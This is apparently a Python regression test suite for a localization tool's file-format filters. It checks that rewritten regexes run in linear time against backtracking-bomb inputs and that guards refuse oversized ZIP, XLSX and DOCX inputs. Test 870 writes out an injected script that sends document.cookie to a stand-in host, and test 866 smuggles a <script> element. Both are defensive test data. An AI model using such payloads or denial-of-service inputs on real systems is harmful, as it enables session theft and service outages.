"""Security regressions, 2026-12 review run 2, filters group (#853,
#854, #860-#862, #864-#871, #927). Offline; throwaway LOC_TMS_DATA_DIR; ASCII-only prints.

Each CPU finding is checked with a timing test whose input took seconds on the old code and
runs in milliseconds now, plus a behaviour check that ordinary files still parse the same.

Run directly (python tests/verify_sec_locos2_filters.py) or through test_verify_suites.py.
Final line: "SEC LOCOS2 FILTERS OK".
"""

import os
import random
import re
import sys
import time
import types

_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
os.chdir(_ROOT)
sys.path.insert(0, _ROOT)
from tests._bootstrap import init_env

init_env("loctms_sec_locos2_filters_")

_RAN: list[str] = []


def _fail(msg):
    print("FAIL:", ascii(msg))
    sys.exit(1)


def _ok(cond, msg):
    if not cond:
        _fail(msg)


def _ran(name):
    _RAN.append(name)


def _timed(fn, *a, **kw):
    t0 = time.perf_counter()
    try:
        out = fn(*a, **kw)
    except Exception as e:  # a refusal is fine: only the time matters for these checks
        out = e
    return out, time.perf_counter() - t0


# Budget for one hostile call. The old code took several seconds on every input below.
FAST_S = 0.5


def test_853_hhp_keyval_linear():
    _ran("test_853_hhp_keyval_linear")
    from app.filters import htmlhelp_filter as hh

    # Same answers as the old regexes on ordinary and odd lines.
    old_kv = re.compile(r"\A(\s*)([^=\r\n]+?)(\s*=[ \t]*)(.*?)([ \t]*)\Z")
    old_win = re.compile(r'\A(\s*[^=\r\n]+?\s*=\s*")([^"\r\n]*)(")')
    rng = random.Random(853)
    alphabet = ' \t=a"b,\xa0'
    lines = ["Title=My Help", "  Title =  My Help  ", "=x", " =x", "a=", "a= \t", "x"]
    lines += ['main="Caption",,"x"', ' main = "Cap" ', 'w=  ""', 'w="open', '="x"']
    lines += ["".join(rng.choice(alphabet) for _ in range(rng.randint(0, 12))) for _ in range(3000)]
    for body in lines:
        m = old_kv.match(body)
        got = hh._keyval(body)
        want = (m.group(2).strip(), m.start(4), m.end(4)) if m else None
        _ok(got == want, f"853 keyval {body!r}: {got} != {want}")
        w = old_win.match(body)
        got_w = hh._window_caption(body)
        want_w = (w.start(2), w.end(2)) if w else None
        _ok(got_w == want_w, f"853 window {body!r}: {got_w} != {want_w}")

    # A normal project still yields its title, caption and language.
    proj = (
        b"[OPTIONS]\r\nTitle = My Help \r\nLanguage=0x419 Russian\r\n"
        b'[WINDOWS]\r\nmain="Main Window",,\r\n'
    )
    res = hh.HhpFilter().parse(proj)
    _ok([u.text for u in res.units] == ["My Help", "Main Window"], f"853 units {res.units}")
    _ok(hh.hhp_code_page(proj) == 1251, "853 Language= code page")

    # Hostile lines: blanks with no '=' (old: about 4 s each, cubic).
    for data in (b"[OPTIONS]\r\n" + b"\t " * 700, b"[WINDOWS]\r\n" + b" " * 1400 + b"x"):
        _out, dt = _timed(hh.hhp_code_page, data)
        _ok(dt < FAST_S, f"853 hhp_code_page took {dt:.2f}s")
        _out, dt = _timed(hh.HhpFilter().parse, data)
        _ok(dt < FAST_S, f"853 HhpFilter.parse took {dt:.2f}s")
    print("  853 .hhp key=value and window lines split in linear time OK")


def test_854_xml_internal_subset_linear():
    _ran("test_854_xml_internal_subset_linear")
    from app.filters import bilingua_adapter, xml_its

    old = re.compile(r"""<!DOCTYPE\b(?:[^>\["']|"[^"]*"|'[^']*')*\[""", re.IGNORECASE)
    rng = random.Random(854)
    pieces = ["<!DOCTYPE", "<!doctype", " a", '"', "'", "[", ">", "<", "x", " ", "<!DOCTYPEx"]
    cases = [
        '<!DOCTYPE r [<!ENTITY e "x">]><r/>',
        '<!DOCTYPE r SYSTEM "a[b"><r/>',
        "<!DOCTYPE r><r>[</r>",
        '<!-- <!DOCTYPE x " --><!DOCTYPE r [ <!ENTITY e "v"> ]><r/>',
        '<!DOCTYPE a "<!DOCTYPE b [" ><r/>',
    ]
    cases += ["".join(rng.choice(pieces) for _ in range(rng.randint(0, 14))) for _ in range(5000)]
    for t in cases:
        _ok(
            xml_its._has_internal_subset(t) == bool(old.search(t)),
            f"854 subset answer differs on {t!r}",
        )
    # Still refused at the door.
    try:
        xml_its._parse_tree('<!DOCTYPE r [<!ENTITY e "x">]><r>&e;</r>')
        _fail("854 an internal subset must be refused")
    except xml_its.XmlFilterError:
        pass

    # The .xml router still finds the root past the prolog, and gives up on broken prologs.
    from app.filters import xml_resource

    for t, want in (
        ('<?xml version="1.0"?><!-- c --><!DOCTYPE r [<!ENTITY a "x">]><resources/>', "resources"),
        ("<?pi x?><![CDATA[x]]><a:properties x='1'>", "properties"),
        ("<!-- open <resources>", ""),
        ("</x><resources>", ""),
        ("text only", ""),
    ):
        _ok(xml_resource.root_name(t) == want, f"854 root_name {t!r}")

    # '<!DOCTYPE a ' repeated, no '>' / '[' / quote (old: about 4 s at 30 KB, quadratic, in
    # both the subset check and the .xml router's root-name scan).
    text = '<?xml version="1.0"?>\n' + "<!DOCTYPE a " * 2500
    _out, dt = _timed(xml_its._has_internal_subset, text)
    _ok(dt < FAST_S, f"854 subset scan took {dt:.2f}s")
    _out, dt = _timed(xml_resource.root_name, text)
    _ok(dt < FAST_S, f"854 root_name took {dt:.2f}s")
    _out, dt = _timed(bilingua_adapter.decode_gate, "xml", text.encode())
    _ok(dt < FAST_S, f"854 xml decode gate took {dt:.2f}s")
    # Quoted literals chained across many DOCTYPE starts stay linear too.
    text = '<!DOCTYPE a "' + "<!DOCTYPE a ' \" " * 2500
    _out, dt = _timed(xml_its._has_internal_subset, text)
    _ok(dt < FAST_S, f"854 quoted subset scan took {dt:.2f}s")
    print("  854 DOCTYPE internal-subset check runs in linear time OK")


def test_860_alt_anchor_index():
    _ran("test_860_alt_anchor_index")
    from app.filters import a11y
    from app.filters.html_filter import HtmlFilter
    from app.filters.markdown_filter import MarkdownFilter

    # Same answer as anchor_for, for document-order spans and for any other order.
    rng = random.Random(860)
    for _ in range(400):
        spans, pos = [], 0
        for k in range(rng.randint(0, 8)):
            pos += rng.randint(0, 3)
            end = pos + rng.randint(0, 3)
            spans.append((pos, end, k))
            pos = end + rng.randint(0, 2)
        if rng.random() < 0.3:
            rng.shuffle(spans)
        idx = a11y.AnchorIndex(spans)
        for q in range(-1, pos + 3):
            _ok(idx(q) == a11y.anchor_for(q, spans), f"860 anchor {q} {spans}")

    # Many units x many images (old: about 3 s for 2000 spans x 40k images).
    spans = [(i, i, i) for i in range(2000)]
    idx = a11y.AnchorIndex(spans)
    _out, dt = _timed(lambda: [idx(i % 2000) for i in range(40000)])
    _ok(dt < FAST_S, f"860 40k anchors took {dt:.2f}s")
    md = ("t " + "![](a)" * 20 + "\n\n") * 2000
    res, dt = _timed(MarkdownFilter().parse, md.encode())
    _ok(not isinstance(res, Exception), f"860 md parse: {res!r}")
    _ok(dt < 3 * FAST_S, f"860 md parse took {dt:.2f}s")
    html = "<html><body>" + ("<p>t" + "<img src=a>" * 3 + "</p>") * 300 + "</body></html>"
    res = HtmlFilter().parse(html.encode())
    first = res.skeleton["a11y_images"]["missing_alt"][:4]
    _ok([f["unit"] for f in first] == [0, 0, 0, 1], f"860 html anchors {first}")
    print("  860 missing-alt anchors resolve by binary search OK")


def test_865_missing_alt_findings_capped():
    _ran("test_865_missing_alt_findings_capped")
    import json

    from app.filters import a11y, bilingua_adapter
    from app.filters.html_filter import HtmlFilter
    from app.filters.markdown_filter import MarkdownFilter
    from app.services import ingest

    cap = a11y.MAX_MISSING_ALT
    n = cap * 3
    md = ("t " + "![](a)" * 30 + "\n\n") * (n // 30) + "![ok](b)\n"
    info = MarkdownFilter().parse(md.encode()).skeleton["a11y_images"]
    _ok(info["images"] == n + 1, f"865 md image count {info['images']}")
    _ok(len(info["missing_alt"]) == cap, f"865 md findings {len(info['missing_alt'])}")
    html = "<html><body>" + ("<p>t" + "<img src=a>" * 30 + "</p>") * (n // 30) + "</body></html>"
    info = HtmlFilter().parse(html.encode()).skeleton["a11y_images"]
    _ok(info["images"] == n and len(info["missing_alt"]) == cap, "865 html findings capped")

    # Ingest copies at most the cap, even from an older, uncapped skeleton.
    sk = {"a11y_images": {"images": n, "missing_alt": [a11y.missing_alt("empty", 0, "a")] * n}}
    _ok(len(ingest._a11y_alt_flags(sk, {0: 0}, 1)) == cap, "865 ingest flags capped")

    # Bilingua: the wheel's per-unit lists are read only as far as the cap needs.
    entry = [{"kind": "empty", "where": "a"}, {"kind": "odd"}, {"kind": "missing", "where": 3}]
    for raw in (json.dumps(entry), " [ ] ", "[1,", "{}", "nope", json.dumps(entry * 2)):
        try:
            items = json.loads(raw)
            want = (
                [
                    (i["kind"], i.get("where") if isinstance(i.get("where"), str) else "")
                    for i in items
                    if isinstance(i, dict) and i.get("kind") in ("missing", "empty")
                ]
                if isinstance(items, list)
                else None
            )
        except ValueError:
            want = None
        got = bilingua_adapter._a11y_findings(raw, 100)
        _ok(got == want, f"865 findings {raw!r}: {got} != {want}")

    class _Doc:
        def unit_extras(self, names):
            big = json.dumps([{"kind": "empty", "where": "a"}] * n)
            return [
                {
                    "unit": 0,
                    "segments": ["s0"],
                    "extra": {
                        bilingua_adapter._A11Y_IMAGES: str(n),
                        bilingua_adapter._A11Y_MISSING_ALT: big,
                    },
                },
                {
                    "unit": 1,
                    "segments": ["s1"],
                    "extra": {
                        bilingua_adapter._A11Y_IMAGES: str(n),
                        bilingua_adapter._A11Y_EMPTY_ALT: "\n".join(["b"] * n),
                    },
                },
            ]

    locos = [{"segment_id": "s0", "p_index": 0}, {"segment_id": "s1", "p_index": 1}]
    got = bilingua_adapter.a11y_images(_Doc(), locos)
    _ok(got["images"] == 2 * n, f"865 bilingua image count {got['images']}")
    _ok(len(got["missing_alt"]) == cap, f"865 bilingua findings {len(got['missing_alt'])}")

    class _EmptyOnly(_Doc):
        def unit_extras(self, names):
            return super().unit_extras(names)[1:]

    got = bilingua_adapter.a11y_images(_EmptyOnly(), locos)
    _ok(len(got["missing_alt"]) == cap, "865 bilingua empty-alt names capped")
    print("  865 missing-alt findings capped per document, image count exact OK")


def _same_tokens(old, new, texts, groups, label):
    for t in texts:
        a, b = old.match(t), new.match(t)
        sa = a and (a.end(), *(a.group(g) for g in groups))
        sb = b and (b.end(), *(b.group(g) for g in groups))
        _ok(sa == sb, f"{label} {t!r}: {sa} != {sb}")


def test_861_plist_start_tag_linear():
    _ran("test_861_plist_start_tag_linear")
    from app.filters import apple_filter as af

    old = re.compile(
        r"<!--.*?-->"
        r"|<!\[CDATA\[(?P<cdata>.*?)\]\]>"
        r"|<\?.*?\?>"
        r"|<!DOCTYPE\s+plist\b[^<>\[\]]*>"
        r"|<(?P<close>/)?(?P<name>[A-Za-z_][\w.:-]*)(?P<attrs>(?:\s[^<>]*?)?)\s*(?P<empty>/)?>",
        re.S,
    )
    rng = random.Random(861)
    pieces = ["<", "/", ">", " ", "\t", "a", "plist", "=", '"', "x", "<!--", "-->", "?"]
    texts = ["<plist>", "<plist version='1.0'>", "<true/>", "<true />", "<a/ >", "</dict >"]
    texts += [
        "<" + "".join(rng.choice(pieces) for _ in range(rng.randint(0, 10))) for _ in range(4000)
    ]
    _same_tokens(old, af._XML_TOKEN, texts, ("cdata", "close", "name", "empty"), "861")
    good = b'<?xml version="1.0"?><plist version="1.0"><dict><key>a</key><string>Hi</string>'
    good += b"<key>b</key><true /></dict></plist>"
    _ok([u.text for u in af.PlistFilter().parse(good).units] == ["Hi"], "861 plist parse")
    # One '<' and a long run of blanks (old: about 3 s at 8 KB, quadratic).
    _out, dt = _timed(af.read_plist, b"<plist" + b" " * 8000)
    _ok(isinstance(_out, Exception), "861 malformed plist refused")
    _ok(dt < FAST_S, f"861 read_plist took {dt:.2f}s")
    print("  861 plist start tags scanned in linear time OK")


def test_862_printf_flags_possessive():
    _ran("test_862_printf_flags_possessive")
    from app.filters import apple_filter as af
    from app.filters import rc_filter, xliff_filter

    olds = {
        "apple": (
            af.APPLE_PH,
            re.compile(
                r"%(?:\d+\$)?#@[A-Za-z_][A-Za-z0-9_]*@"
                r"|%arg(?![A-Za-z0-9_])"
                r"|%(?:\d+\$)?[-+ #0']*(?:\d+|\*)?(?:\.(?:\d+|\*))?(?:hh|h|ll|l|q|L|z|t|j)?"
                r"[@diouxXcCsSpaAeEfFgGD]"
            ),
        ),
        "rc": (
            rc_filter._PLACEHOLDER_SRC_RE,
            re.compile(
                r"%%|%[1-9]\d?(?:![^!\n]{1,12}!)?|%[-+#0]*(?:\d+|\*)?(?:\.(?:\d+|\*))?"
                r"(?:hh|h|ll|l|L|z|j|t|I64|I32|I|w)?[diouxXeEfFgGaAcCsSpn]"
            ),
        ),
        "xliff": (
            xliff_filter._ORDER_BOUND_CODE,
            re.compile(
                r"%(?!\d+\$)[-+ #0']*(?:\d+|\*)?(?:\.(?:\d+|\*))?(?:hh|h|ll|l|q|L|z|t|j|I64|I32|I)?"
                r"[@diouxXcCsSpaAeEfFgG]|\{\}"
            ),
        ),
    }
    rng = random.Random(862)
    alphabet = "%0012$-+ #'.*hlqLzI64sd@xy"
    texts = ["%05d", "%-08.3f", "%1$@", "%00s", "%0*d", "%#@n@", "%lld", "%I64d", "{}", "%%"]
    texts += ["".join(rng.choice(alphabet) for _ in range(rng.randint(1, 10))) for _ in range(4000)]
    for label, (new, old) in olds.items():
        for t in texts:
            a = [m.span() for m in old.finditer(t)]
            b = [m.span() for m in new.finditer(t)]
            _ok(a == b, f"862 {label} {t!r}: {a} != {b}")
        # '%' and a run of zeros (old: about 3 s at 6000 zeros, quadratic).
        _out, dt = _timed(new.sub, "", "a %" + "0" * 6000 + "y")
        _ok(dt < FAST_S, f"862 {label} took {dt:.2f}s")
    print("  862 printf flags no longer backtrack into the width OK")


def test_864_plist_doctype_prescan_linear():
    _ran("test_864_plist_doctype_prescan_linear")
    from app.filters import apple_filter as af
    from app.filters import bilingua_adapter

    old = re.compile(r"<!DOCTYPE[^>]*\[")
    rng = random.Random(864)
    pieces = ["<!DOCTYPE", " a", "[", ">", "<", "x", "<!ENTITY"]
    texts = ["".join(rng.choice(pieces) for _ in range(rng.randint(0, 10))) for _ in range(4000)]
    for t in texts:
        want = "<!ENTITY" in t or bool(old.search(t))
        _ok(af.declares_dtd(t) == want, f"864 {t!r}")
    # '<!DOCTYPE ' repeated, no '>' (old: about 3 s at 150 KB, quadratic).
    data = b'<?xml version="1.0"?>' + b"<!DOCTYPE " * 15000
    _out, dt = _timed(bilingua_adapter.decode_gate, "plist", data)
    _ok(dt < FAST_S, f"864 plist gate took {dt:.2f}s")
    _out, dt = _timed(af.read_plist, data)
    _ok(dt < FAST_S, f"864 read_plist took {dt:.2f}s")
    try:
        af.read_plist(b'<?xml version="1.0"?><!DOCTYPE plist [<!ELEMENT a ANY>]><plist/>')
        _fail("864 an internal subset must be refused")
    except af.PlistError:
        pass
    print("  864 plist DOCTYPE prescan runs in linear time OK")


def test_866_html_guard_comment_ends_linear():
    _ran("test_866_html_guard_comment_ends_linear")
    from app.filters import html_guard

    def old_end(text, p):
        if text.startswith(">", p):
            return p + 1
        if text.startswith("->", p):
            return p + 2
        a, b = text.find("-->", p), text.find("--!>", p)
        ends = [x + 3 for x in (a,) if x != -1] + [x + 4 for x in (b,) if x != -1]
        return min(ends) if ends else len(text)

    rng = random.Random(866)
    pieces = ["<!--", "-->", "--!>", "-", ">", "x", "!"]
    for _ in range(1500):
        t = "".join(rng.choice(pieces) for _ in range(rng.randint(0, 14)))
        memo: dict = {}
        p = 0
        while p <= len(t):  # increasing positions on one memo, as browser_view calls it
            got = html_guard._comment_end(t, p, memo)
            _ok(got == old_end(t, p), f"866 comment end {t!r} at {p}")
            p += rng.randint(1, 3)
    # Many comments and no '--!>' (old: seconds per browser pass, quadratic).
    before = "<html><body><p>Hello</p>" + "<!---->" * 20000 + "</body></html>"
    after = before.replace("Hello", "Hola")
    _out, dt = _timed(html_guard.check_build, before, after, xml=False)
    _ok(_out is None, f"866 check_build: {_out!r}")
    _ok(dt < 3 * FAST_S, f"866 check_build took {dt:.2f}s")
    before = "<html><body><p>Hello</p>" + "<!----!>" * 20000 + "</body></html>"
    _out, dt = _timed(html_guard.check_build, before, before.replace("Hello", "Hola"), xml=False)
    _ok(dt < 3 * FAST_S, f"866 check_build (no '-->') took {dt:.2f}s")
    # The guard still refuses a smuggled element.
    try:
        html_guard.check_build(before, before.replace("Hello", "<script>x</script>"), xml=False)
        _fail("866 a new <script> must be refused")
    except html_guard.UnsafeMarkupRefused as e:
        _ok("script" in str(e), f"866 refusal {e!r}")
    print("  866 export guard finds comment ends in linear time OK")


def test_867_svg_style_prop_linear():
    _ran("test_867_svg_style_prop_linear")
    from app.filters import image_filter as imf

    old = r"(?:^|(?<=[;\s])){prop}\s*:\s*([^;!]*?)\s*(?=[;!]|$)"

    def old_span(tok, prop):
        span = imf._svg_attr_spans(tok).get("style")
        if span is None:
            return None
        start, end = span
        if tok[start : start + 1] in ("'", '"'):
            start, end = start + 1, end - 1
        m = re.compile(old.format(prop=re.escape(prop)), re.I).search(tok[start:end])
        if m is None or not m.group(1):
            return None
        return (start + m.start(1), start + m.end(1))

    rng = random.Random(867)
    pieces = ["text-anchor", "TEXT-ANCHOR", ":", ";", "!", " ", "\t", "\n", "end", "x", "a-"]
    for _ in range(4000):
        style = "".join(rng.choice(pieces) for _ in range(rng.randint(0, 10)))
        tok = f'<text style="{style}">'
        _ok(
            imf._style_prop_span(tok, "text-anchor") == old_span(tok, "text-anchor"),
            f"867 span {style!r}",
        )
    # RTL export of a label whose style holds a long blank run (old: seconds, quadratic).
    blanks = " " * 12000
    svg = (
        '<svg xmlns="http://www.w3.org/2000/svg">'
        f'<text x="1" y="2" style="text-anchor:{blanks}x{blanks}y">Hello</text></svg>'
    ).encode()
    res = imf.ImageFilter().parse(svg)
    _ok(len(res.units) == 1, f"867 svg units {res.units}")
    out, dt = _timed(imf.ImageFilter().build_localized, svg, {"0": "marhaba"}, "ar")
    _ok(isinstance(out, bytes) and b"marhaba" in out, f"867 svg build: {out!r:.200}")
    _ok(dt < FAST_S, f"867 svg rtl build took {dt:.2f}s")
    plain = b'<svg xmlns="http://www.w3.org/2000/svg">'
    plain += b'<text style="text-anchor: start ;">Hi</text></svg>'
    out = imf.ImageFilter().build_localized(plain, {"0": "marhaba"}, "ar")
    _ok(b"text-anchor: end ;" in out, f"867 anchor mirrored: {out!r}")
    print("  867 SVG inline style values found in linear time OK")


def test_868_md_code_spans_linear():
    _ran("test_868_md_code_spans_linear")
    from app.filters import md_emphasis as me

    old = re.compile(
        r"(?P<tick>`+)[\s\S]*?(?<!`)(?P=tick)(?!`)"
        r"|<[^<>\s][^<>]*>"
        r"|\]\([^()\s]*(?:\s+\"[^\"]*\")?\)"
        r"|⟦/?[a-z]?\d+⟧"
    )
    # Same regions as the old regex wherever backtick runs pair up as CommonMark reads them.
    rng = random.Random(868)
    pieces = [" `c` ", " ``c`` ", " ``a`b`` ", "<b>", "<", ">", "](u)", '](u "t")', "⟦p1⟧"]
    pieces += ["*x*", "_y_", " ", "a", "]", "("]
    for _ in range(3000):
        t = "".join(rng.choice(pieces) for _ in range(rng.randint(0, 9)))
        want = [m.span() for m in old.finditer(t)]
        _ok(me._protected(t) == want, f"868 regions {t!r}: {me._protected(t)} != {want}")
    _ok(me._protected("``a` b``") == [(0, 8)], "868 a longer run closes only on its length")
    _ok(me._protected("`a") == [], "868 an unpaired run is text")
    # A code span still shields its marks; emphasis outside is still repaired.
    _ok(
        me.fix_cjk_emphasis("__a__ b", "`__x__` __強調__テキスト") == "`__x__` **強調**テキスト",
        "868 fix",
    )
    # '*' and a run of backticks (old: about 2.5 s at 700, cubic).
    for src, new in (("*a* b", "*" + "`" * 700), ("*a* " + "`" * 700, "*b* c")):
        _out, dt = _timed(me.fix_cjk_emphasis, src, new)
        _ok(dt < FAST_S, f"868 fix_cjk_emphasis took {dt:.2f}s")
    _out, dt = _timed(me.fix_cjk_autolinks, "http://x " + "`" * 700, "http://x " + "`" * 700)
    _ok(dt < FAST_S, f"868 fix_cjk_autolinks took {dt:.2f}s")
    print("  868 Markdown code spans paired in linear time OK")


def _rezip(data: bytes, name: str, old: bytes, new: bytes) -> bytes:
    import io
    import zipfile

    out = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(data)) as src, zipfile.ZipFile(out, "w") as dst:
        for info in src.infolist():
            body = src.read(info)
            if info.filename == name:
                _ok(old in body, f"rezip: {old!r} not in {name}")
                body = body.replace(old, new)
            dst.writestr(info.filename, body, zipfile.ZIP_DEFLATED)
    return out.getvalue()


def test_869_xlsx_guard_reads_strict():
    _ran("test_869_xlsx_guard_reads_strict")
    from app.filters import ooxml_strict, xlsx_guard
    from app.filters.base import InputLimitError
    from tests.fixtures.formats.ooxml_strict import make_strict as M

    good = M.make_xlsx()
    _ok(ooxml_strict.is_strict(good), "869 fixture is Strict")
    xlsx_guard.check(good)  # an ordinary Strict workbook still passes
    merged = b'</sheetData><mergeCells count="1"><mergeCell ref="C1:XFD400"/></mergeCells>'
    bomb = _rezip(good, "xl/worksheets/sheet1.xml", b"</sheetData>", merged)
    _ok(len(bomb) < 10_000, f"869 bomb is {len(bomb)} bytes")
    for data in (bomb, ooxml_strict.to_transitional(bomb, "XLSX file")[0]):
        try:
            xlsx_guard.check(data)
            _fail("869 a 6.5M-cell merge range must be refused")
        except InputLimitError:
            pass
    rows = "".join(f'<row r="{r}"><c r="A{r}"><v>1</v></c></row>' for r in range(1, 400))
    tall = _rezip(
        good, "xl/worksheets/sheet2.xml", b"</sheetData>", rows.encode() + b"</sheetData>"
    )
    xlsx_guard.check(tall)  # under every limit
    print("  869 xlsx_guard measures Strict Open XML workbooks OK")


def test_870_xslt_element_script_not_text():
    _ran("test_870_xslt_element_script_not_text")
    from app.filters import bilingua_adapter
    from app.filters.html_guard import UnsafeMarkupRefused
    from app.filters.xslt_filter import XsltFilter

    def sheet(name: str) -> bytes:
        return (
            '<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">'
            '<xsl:template match="/"><html><body><p>Welcome to the site</p>'
            f'<xsl:element name="{name}">var greeting = "Hello world";</xsl:element>'
            "</body></html></xsl:template></xsl:stylesheet>"
        ).encode()

    for name in ("script", "SCRIPT", "style", "h:script", "scr&#105;pt", "{$tag}", "s{$x}"):
        units = [u.text for u in XsltFilter().parse(sheet(name)).units]
        _ok(units == ["Welcome to the site"], f"870 {name!r} offered {units}")
    for name in ("p", "h{$level}", "scriptx", "{$tag}x"):
        units = [u.text for u in XsltFilter().parse(sheet(name)).units]
        want = ["Welcome to the site", 'var greeting = "Hello world";']
        if name == "{$tag}x":
            want = want[:1]  # the fixed text before '{' is empty: could be anything
        _ok(units == want, f"870 {name!r} units {units}")

    # Bilingua path: the export guard refuses a changed script body, passes a text change.
    src = sheet("script")
    good = src.replace(b"Welcome to the site", b"Bienvenue")
    bilingua_adapter._BUILD_GUARDS["xslt"](src, good)
    evil = good.replace(b'"Hello world";', b'"Hola"; fetch("//x.invalid/?c="+document.cookie);')
    try:
        bilingua_adapter._BUILD_GUARDS["xslt"](src, evil)
        _fail("870 a changed script body must be refused")
    except UnsafeMarkupRefused:
        pass
    print("  870 xsl:element script/style content is code, never a unit OK")


def _zip(members, method=None) -> bytes:
    import io
    import zipfile

    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as z:
        for name, body, *how in members:
            z.writestr(name, body, how[0] if how else (method or zipfile.ZIP_DEFLATED))
    return out.getvalue()


def test_871_zip_batch_counts_package_documents():
    _ran("test_871_zip_batch_counts_package_documents")
    import zipfile
    from unittest.mock import patch

    from app import config
    from app.filters import sdl_package, zip_batch
    from app.filters.base import InputLimitError

    fx = os.path.join(_ROOT, "tests", "fixtures", "formats")
    with open(os.path.join(fx, "sdlpackage", "demo.sdlproj"), "rb") as fh:
        proj = fh.read().replace(b"\r\n", b"\n")
    with open(os.path.join(fx, "catxliff", "sample.sdlxliff"), "rb") as fh:
        de = fh.read().replace(b"\r\n", b"\n")
    fr = de.replace(b'target-language="de-DE"', b'target-language="fr-FR"')

    def package(n_per_lang=1, manifest=proj):
        members = [("demo.sdlproj", manifest, zipfile.ZIP_STORED)]
        for i in range(n_per_lang):
            members += [(f"de-DE/f{i}.sdlxliff", de), (f"fr-FR/f{i}.sdlxliff", fr)]
        return _zip(members)

    pkg2 = package()  # two target files: two documents
    _ok(len(sdl_package.inspect(pkg2).targets) == 2, "871 fixture has 2 targets")
    batch = _zip([("a.sdlppx", pkg2), ("b.sdlppx", pkg2), ("c.sdlppx", pkg2), ("d.md", b"# Hi")])
    with patch.object(config, "ZIP_BATCH_MAX_DOCUMENTS", 7):
        _ok(len(zip_batch.expand(batch).members) == 4, "871 seven documents fit seven")
    with patch.object(config, "ZIP_BATCH_MAX_DOCUMENTS", 6):
        try:
            zip_batch.expand(batch)
            _fail("871 four members making seven documents must be refused at six")
        except InputLimitError as e:
            _ok("ZIP_BATCH_MAX_DOCUMENTS" in str(e), f"871 refusal {e}")

    # A padded manifest copied once per target file is bounded per package and per batch.
    cut = proj.rfind(b"</PackageProject>")
    # random letters: an outer batch must not trip the compression-ratio guard
    noise = "".join(random.Random(871).choices("abcdefghij", k=2 * 1024 * 1024)).encode()
    padded = proj[:cut] + b"<!--" + noise + b"-->" + proj[cut:]
    big = package(n_per_lang=70, manifest=padded)  # 140 copies x 2 MiB = 280 MiB
    try:
        sdl_package.inspect(big)
        _fail("871 280 MiB of .sdlproj copies must be refused")
    except InputLimitError as e:
        _ok(".sdlproj" in str(e), f"871 refusal {e}")
    mid = package(n_per_lang=40, manifest=padded)  # 80 copies x 2 MiB = 160 MiB: fits alone
    _ok(len(sdl_package.inspect(mid).targets) == 80, "871 160 MiB of copies fits")
    try:
        zip_batch.expand(_zip([("a.sdlppx", mid), ("b.sdlppx", mid)]))
        _fail("871 two packages making 320 MiB of copies must be refused")
    except InputLimitError as e:
        _ok(".sdlproj" in str(e), f"871 batch refusal {e}")
    print("  871 ZIP batches count package documents and .sdlproj copies OK")


def test_927_line_break_folding_linear():
    _ran("test_927_line_break_folding_linear")
    from app.filters import asciidoc_filter, latex_filter, wiki_filter
    from app.filters.base import fold_breaks

    olds = {
        "blank": re.compile(r"(?:[ \t]*(?:\r\n|\r|\n))+[ \t]*"),
        "latex": re.compile(r"[ \t]*(?:(?:\r\n|\r|\n)[ \t]*)+"),
        "empty": re.compile(r"[ \t]*(?:\r\n|\r|\n)+[ \t]*"),
        "": re.compile(r"[ \t]*(?:\r\n|\r|\n)[ \t]*"),
    }
    dl_old = re.compile(r"(:{2,}|;{2,})(?=[ \t]|$)")
    rng = random.Random(927)
    for _ in range(4000):
        t = "".join(rng.choice(" \t\r\nab:;") for _ in range(rng.randint(0, 12)))
        for merge, old in olds.items():
            want = old.sub("<J>", t)
            got = fold_breaks(t, "<J>", "blank" if merge == "latex" else merge)
            _ok(got == want, f"927 fold {merge!r} {t!r}: {got!r} != {want!r}")
        a = [m.span(1) for m in dl_old.finditer(t)]
        b = [m.span(1) for m in asciidoc_filter._DLIST_DELIM.finditer(t)]
        _ok(a == b, f"927 dlist {t!r}: {b} != {a}")
    # A long run of tabs or colons in a target (old: about 1 to 3 s each at 20 K, quadratic).
    tabs, colons = "a" + "\t" * 20000 + "b", "a" + ":" * 20000 + "b"
    for fn, arg in (
        (asciidoc_filter._text_part, tabs),
        (asciidoc_filter._text_part, colons),
        (wiki_filter._plain, tabs),
    ):
        args = (arg, None) if fn is asciidoc_filter._text_part else (arg,)
        _out, dt = _timed(fn, *args)
        _ok(dt < FAST_S, f"927 {fn.__name__} took {dt:.2f}s")
    _out, dt = _timed(latex_filter._render, tabs, {}, False)
    _ok(dt < FAST_S, f"927 latex render took {dt:.2f}s")
    print("  927 line-break folding and description-list delimiters run in linear time OK")


def test_928_docx_run_budget_counts_every_run():
    _ran("test_928_docx_run_budget_counts_every_run")
    import io

    import docx

    from app import config
    from app.filters import docx_filter
    from app.filters.base import InputLimitError

    buf = io.BytesIO()
    d = docx.Document()
    d.add_paragraph("Hello ").add_run("world")
    d.save(buf)
    docx_filter._check_markup_budget(buf.getvalue())  # an ordinary document passes

    over = 2 * config.MAX_DOCUMENT_SEGMENTS + 1
    w = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"'
    q = 'xmlns:q="http://schemas.openxmlformats.org/wordprocessingml/2006/main"'
    for ns, run in ((w, "<w:r/>"), (w, "<w:r\n/>"), (q, "<q:r></q:r>"), (w, "<w:r\t>x</w:r>")):
        body = f"<w:document {ns} {w if ns != w else ''}><w:body><w:p>{run * over}</w:p>"
        body += "</w:body></w:document>"
        data = _zip([("word/document.xml", body.encode())])
        try:
            docx_filter._check_markup_budget(data)
            _fail(f"928 {over} runs written {run!r} must be refused")
        except InputLimitError:
            pass
    print("  928 DOCX run budget counts every run start tag OK")


def main():
    test_853_hhp_keyval_linear()
    test_854_xml_internal_subset_linear()
    test_860_alt_anchor_index()
    test_865_missing_alt_findings_capped()
    test_861_plist_start_tag_linear()
    test_862_printf_flags_possessive()
    test_864_plist_doctype_prescan_linear()
    test_866_html_guard_comment_ends_linear()
    test_867_svg_style_prop_linear()
    test_868_md_code_spans_linear()
    test_869_xlsx_guard_reads_strict()
    test_870_xslt_element_script_not_text()
    test_871_zip_batch_counts_package_documents()
    test_927_line_break_folding_linear()
    test_928_docx_run_budget_counts_every_run()
    defined = {
        n
        for n, v in globals().items()
        if n.startswith("test_") and isinstance(v, types.FunctionType)
    }
    missing = sorted(defined - set(_RAN))
    _ok(not missing, f"tests defined but not run: {missing}")
    print("SEC LOCOS2 FILTERS OK")


if __name__ == "__main__":
    main()
